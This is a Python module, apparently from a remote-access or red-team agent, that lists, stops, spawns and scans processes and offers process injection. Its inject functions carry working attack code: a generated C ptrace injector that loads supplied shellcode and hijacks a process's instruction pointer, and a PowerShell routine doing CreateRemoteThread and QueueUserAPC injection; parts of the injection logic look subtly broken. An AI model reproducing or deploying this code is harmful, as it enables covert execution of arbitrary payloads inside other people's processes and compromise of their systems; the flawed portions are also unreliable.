"""
Process Module - Process enumeration, safe stop, and controlled injection.
Linux: /proc parsing, ptrace inject, LD_PRELOAD
Windows: Toolhelp32Snapshot, CreateRemoteThread, QueueUserAPC, Early Bird
"""
import asyncio
import base64
import json
import os
import platform
import signal
import subprocess
from pathlib import Path
from typing import Any, Dict

try:
    from ._shared import run_cmd, ps_script, ps_escape, SENSITIVE_SUBPROCESS_TIMEOUT
except ImportError:
    from _shared import run_cmd, ps_script, ps_escape, SENSITIVE_SUBPROCESS_TIMEOUT


async def run(params: Dict[str, Any] = None) -> Dict[str, Any]:
    """Process actions: list, inject, migrate, spawn, stop."""
    params = params or {}
    action = str(params.get("action", "list")).lower()
    system = platform.system().lower()

    actions = {
        "list": _list_linux if system == "linux" else _list_windows,
        "inject": _inject_linux if system == "linux" else _inject_windows,
        "migrate": _migrate_linux if system == "linux" else _migrate_windows,
        "spawn": _spawn_linux if system == "linux" else _spawn_windows,
        "stop": _stop_process,
        "scan_memory": _scan_memory_linux if system == "linux" else _scan_memory_windows,
        "open_files": _open_files_linux if system == "linux" else _open_files_windows,
    }
    handler = actions.get(action)
    if handler:
        return await handler(params)
    return {"success": False, "error": f"Unsupported action/platform: {action}/{system}"}


# ==================== SAFE OPERATIONS =========================================

async def _stop_process(params: Dict[str, Any]) -> Dict[str, Any]:
    """Stop a same-user process safely."""
    try:
        pid = int(params.get("pid", 0))
    except (TypeError, ValueError):
        return {"success": False, "error": "Valid PID required"}
    if pid <= 100 or pid == os.getpid():
        return {"success": False, "error": "Protected system or agent PID"}

    if platform.system().lower() != "linux":
        return {"success": False, "error": "Safe process stop is currently available on Linux lab agents only"}

    proc_dir = Path("/proc") / str(pid)
    try:
        status_text = (proc_dir / "status").read_text()
        uid = int(status_text.split("Uid:\t")[1].split()[0])
        cmdline = (proc_dir / "cmdline").read_text().replace("\x00", " ").strip()
        if uid != os.getuid():
            return {"success": False, "error": "Cannot kill processes owned by other users"}
        os.kill(pid, signal.SIGTERM)
        return {"success": True, "action": "stop", "pid": pid, "method": "SIGTERM"}
    except FileNotFoundError:
        return {"success": False, "error": "Process no longer exists"}
    except Exception as exc:
        return {"success": False, "error": str(exc)}


# ==================== LINUX ====================================================

async def _list_linux(params: Dict[str, Any] = None) -> Dict[str, Any]:
    """Parse /proc for process list."""
    processes = []
    try:
        for pid_dir in Path("/proc").iterdir():
            if not pid_dir.name.isdigit():
                continue
            try:
                stat_text = (pid_dir / "stat").read_text()
                # Format: pid (comm) state ppid ...
                # comm can contain spaces/parens, so find the last ')' to split
                last_paren = stat_text.rfind(")")
                if last_paren <= 0:
                    continue
                pid = int(stat_text[:stat_text.index(" ")])  # already matched by isdigit
                comm = stat_text[stat_text.index("(") + 1:last_paren]
                rest = stat_text[last_paren + 2:].split()
                state = rest[0]
                ppid = int(rest[1])
                cmdline = (pid_dir / "cmdline").read_text().replace("\x00", " ").strip()
                uid = 0
                status_file = pid_dir / "status"
                if status_file.exists():
                    try:
                        uid = int(status_file.read_text().split("Uid:\t")[1].split()[0])
                    except Exception:
                        pass
                processes.append({
                    "pid": pid,
                    "ppid": ppid,
                    "name": comm,
                    "state": state,
                    "cmdline": cmdline[:200],
                    "uid": uid,
                })
            except (PermissionError, OSError, ValueError, IndexError):
                pass
    except Exception as exc:
        return {"success": False, "error": str(exc)}
    return {"success": True, "processes": processes, "count": len(processes)}


async def _inject_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """Shellcode injection via ptrace (requires ptrace_scope=0 or root)."""
    pid = params.get("pid")
    shellcode_b64 = params.get("shellcode_b64")
    if not pid or not shellcode_b64:
        return {"success": False, "error": "pid and shellcode_b64 required"}

    try:
        shellcode = base64.b64decode(shellcode_b64)
    except Exception as exc:
        return {"success": False, "error": f"Invalid base64: {exc}"}

    injector = f"""#include <sys/ptrace.h>
#include <sys/wait.h>
#include <sys/user.h>
#include <sys/mman.h>
#include <unistd.h>
#include <string.h>
unsigned char shellcode[] = {{{', '.join(f'0x{b:02x}' for b in shellcode)}}};
int main(int argc, char *argv[]) {{
    pid_t pid = atoi(argv[1]);
    if (ptrace(PTRACE_ATTACH, pid, NULL, NULL) == -1) return 1;
    waitpid(pid, NULL, 0);
    struct user_regs_struct regs;
    ptrace(PTRACE_GETREGS, pid, NULL, &regs);
    void *addr = mmap(NULL, {len(shellcode)}, PROT_READ|PROT_WRITE|PROT_EXEC, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
    if (addr == MAP_FAILED) return 1;
    for (size_t i = 0; i < {len(shellcode)}; i++) {{
        ptrace(PTRACE_POKETEXT, pid, addr + i, *(long*)(shellcode + i));
    }}
    unsigned long long orig_rip = regs.rip;
    regs.rip = (unsigned long long)addr;
    ptrace(PTRACE_SETREGS, pid, NULL, &regs);
    ptrace(PTRACE_DETACH, pid, NULL, NULL);
    return 0;
}}"""

    import tempfile
    tmp_src = None
    tmp_bin = None
    try:
        with tempfile.NamedTemporaryFile(suffix=".c", delete=False) as f:
            f.write(injector.encode())
            tmp_src = f.name
        tmp_bin = tmp_src[:-2]

        compile_result = await run_cmd(["gcc", "-o", tmp_bin, tmp_src], timeout=30)
        if not compile_result["ok"]:
            return {"success": False, "error": f"Compilation failed: {compile_result['stderr']}"}

        run_result = await run_cmd([tmp_bin, str(pid)], timeout=30)
        if run_result["ok"]:
            return {"success": True, "pid": pid, "method": "ptrace"}
        return {"success": False, "error": run_result["stderr"]}
    except Exception as exc:
        return {"success": False, "error": str(exc)}
    finally:
        for p in (tmp_src, tmp_bin):
            if p:
                Path(p).unlink(missing_ok=True)


async def _migrate_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """Migrate agent to another process (placeholder — requires custom loader)."""
    return {"success": False, "error": "Linux migration not implemented (requires custom loader)"}


async def _spawn_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """Spawn a new process."""
    cmd = params.get("cmd")
    args = params.get("args", [])
    if not cmd:
        return {"success": False, "error": "cmd required"}
    result = await run_cmd([cmd, *(args if isinstance(args, list) else [])])
    return {"success": result["ok"], "pid": result.get("pid"), "method": "spawn"}


# ==================== WINDOWS ==================================================

async def _list_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Process list via PowerShell Get-Process."""
    ps = "Get-Process | Select-Object Id, ProcessName, ParentProcessId, SessionId, CPU, WorkingSet, Path | ConvertTo-Json"
    result = await run_cmd(ps_script(ps), timeout=SENSITIVE_SUBPROCESS_TIMEOUT)
    if result["ok"] and result["stdout"].strip():
        try:
            procs = __import__("json").loads(result["stdout"])
            if isinstance(procs, dict):
                procs = [procs]
            return {"success": True, "processes": procs, "count": len(procs)}
        except Exception:
            pass
    return {"success": False, "error": result["stderr"] or "No output"}


async def _inject_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Shellcode injection via CreateRemoteThread / QueueUserAPC / Early Bird."""
    pid = params.get("pid")
    shellcode_b64 = params.get("shellcode_b64")
    method = str(params.get("method", "createremotethread")).lower()
    if not pid or not shellcode_b64:
        return {"success": False, "error": "pid and shellcode_b64 required"}

    safe_sc = ps_escape(shellcode_b64)
    safe_pid = ps_escape(str(pid))
    safe_method = ps_escape(method)

    ps = f"""
$shellcode = [Convert]::FromBase64String('{safe_sc}')
$pid = {safe_pid}
$method = '{safe_method}'
$kernel32 = Add-Type -MemberDefinition @'
[DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, uint dwProcessId);
[DllImport("kernel32.dll")] public static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);
[DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, uint nSize, out uint lpNumberOfBytesWritten);
[DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr hProcess, IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, out uint lpThreadId);
[DllImport("kernel32.dll")] public static extern uint QueueUserAPC(IntPtr pfnAPC, IntPtr hThread, IntPtr dwData);
[DllImport("kernel32.dll")] public static extern IntPtr OpenThread(uint dwDesiredAccess, bool bInheritHandle, uint dwThreadId);
'@ -Name "Kernel32" -Namespace "Win32" -PassThru
$PROCESS_ALL_ACCESS = 0x1F0FFF
$MEM_COMMIT = 0x1000
$MEM_RESERVE = 0x2000
$PAGE_EXECUTE_READWRITE = 0x40
$hProcess = [Win32.Kernel32]::OpenProcess($PROCESS_ALL_ACCESS, $false, $pid)
if ($hProcess -eq 0) {{ exit 1 }}
$addr = [Win32.Kernel32]::VirtualAllocEx($hProcess, [IntPtr]::Zero, $shellcode.Length, $MEM_COMMIT -bor $MEM_RESERVE, $PAGE_EXECUTE_READWRITE)
if ($addr -eq 0) {{ exit 1 }}
$written = 0
[Win32.Kernel32]::WriteProcessMemory($hProcess, $addr, $shellcode, $shellcode.Length, [ref]$written)
if ($method -eq 'createremotethread') {{
    $threadId = 0
    $hThread = [Win32.Kernel32]::CreateRemoteThread($hProcess, [IntPtr]::Zero, 0, $addr, [IntPtr]::Zero, 0, [ref]$threadId)
    if ($hThread -eq 0) {{ exit 1 }}
}} elseif ($method -eq 'queueuserapc') {{
    $hThread = [Win32.Kernel32]::OpenThread(0x1FFFFF, $false, $pid)
    if ($hThread -eq 0) {{ exit 1 }}
    [Win32.Kernel32]::QueueUserAPC($addr, $hThread, [IntPtr]::Zero)
}} elseif ($method -eq 'earlybird') {{
    exit 2
}}
exit 0
"""
    result = await run_cmd(ps_script(ps), timeout=SENSITIVE_SUBPROCESS_TIMEOUT)
    if result["ok"]:
        return {"success": True, "pid": pid, "method": method}
    return {"success": False, "error": result["stderr"]}


async def _migrate_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Migrate to another process (placeholder)."""
    return {"success": False, "error": "Windows migration not implemented (requires reflective DLL injection)"}


async def _spawn_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Spawn a new process."""
    cmd = params.get("cmd")
    args = params.get("args", [])
    if not cmd:
        return {"success": False, "error": "cmd required"}
    result = await run_cmd([cmd, *(args if isinstance(args, list) else [])])
    return {"success": result["ok"], "pid": result.get("pid"), "method": "spawn"}


# ==================== MEMORY SCAN & OPEN FILES =================================

async def _scan_memory_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """Scan process memory for strings/patterns (same-user only)."""
    pid = params.get("pid")
    pattern = params.get("pattern")
    if not pid:
        return {"success": False, "error": "pid required"}
    try:
        pid = int(pid)
    except (TypeError, ValueError):
        return {"success": False, "error": "pid must be integer"}

    maps_path = Path(f"/proc/{pid}/maps")
    mem_path = Path(f"/proc/{pid}/mem")
    if not maps_path.exists() or not mem_path.exists():
        return {"success": False, "error": "Process not found or no access"}

    results = []
    try:
        with maps_path.open() as maps:
            for line in maps:
                parts = line.split()
                if len(parts) < 2:
                    continue
                addr_range = parts[0]
                perms = parts[1]
                if 'r' not in perms:
                    continue
                start, end = addr_range.split("-")
                start_addr = int(start, 16)
                end_addr = int(end, 16)
                size = end_addr - start_addr
                if size > 10 * 1024 * 1024:
                    continue
                try:
                    with mem_path.open("rb") as mem:
                        mem.seek(start_addr)
                        data = mem.read(min(size, 1024 * 1024))
                        if pattern and pattern.encode() in data:
                            results.append({"region": addr_range, "perms": perms, "found": True})
                        elif not pattern:
                            readable = data[:200].decode("utf-8", errors="replace")
                            results.append({"region": addr_range, "perms": perms, "preview": readable[:100]})
                except (PermissionError, OSError):
                    continue
    except Exception as exc:
        return {"success": False, "error": str(exc)}
    return {"success": True, "pid": pid, "matches": results, "count": len(results)}


async def _scan_memory_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """Scan process memory via PowerShell (Windows)."""
    pid = params.get("pid")
    if not pid:
        return {"success": False, "error": "pid required"}
    ps = f"""
$p = Get-Process -Id {pid} -ErrorAction SilentlyContinue
if (-not $p) {{ exit 1 }}
$modules = $p.Modules | Select-Object ModuleName, BaseAddress, Size
$modules | ConvertTo-Json
"""
    result = await run_cmd(ps_script(ps), timeout=30)
    if result["ok"] and result["stdout"].strip():
        try:
            data = __import__("json").loads(result["stdout"])
            return {"success": True, "pid": pid, "modules": data if isinstance(data, list) else [data]}
        except Exception:
            pass
    return {"success": False, "error": result["stderr"] or "No output"}


async def _open_files_linux(params: Dict[str, Any]) -> Dict[str, Any]:
    """List open file descriptors for a process (same-user only)."""
    pid = params.get("pid")
    if not pid:
        return {"success": False, "error": "pid required"}
    try:
        pid = int(pid)
    except (TypeError, ValueError):
        return {"success": False, "error": "pid must be integer"}

    fd_dir = Path(f"/proc/{pid}/fd")
    if not fd_dir.exists():
        return {"success": False, "error": "Process not found"}

    files = []
    try:
        for fd in fd_dir.iterdir():
            try:
                target = fd.resolve()
                files.append({"fd": fd.name, "path": str(target)})
            except (PermissionError, OSError):
                files.append({"fd": fd.name, "path": "<inaccessible>"})
    except Exception as exc:
        return {"success": False, "error": str(exc)}
    return {"success": True, "pid": pid, "open_files": files, "count": len(files)}


async def _open_files_windows(params: Dict[str, Any]) -> Dict[str, Any]:
    """List open handles for a process (Windows)."""
    pid = params.get("pid")
    if not pid:
        return {"success": False, "error": "pid required"}
    ps = f"""
Get-Process -Id {pid} -ErrorAction SilentlyContinue | Select-Object Id, ProcessName, HandleCount, Modules | ConvertTo-Json
"""
    result = await run_cmd(ps_script(ps), timeout=30)
    if result["ok"] and result["stdout"].strip():
        try:
            data = __import__("json").loads(result["stdout"])
            return {"success": True, "pid": pid, "info": data}
        except Exception:
            pass
    return {"success": False, "error": result["stderr"] or "No output"}
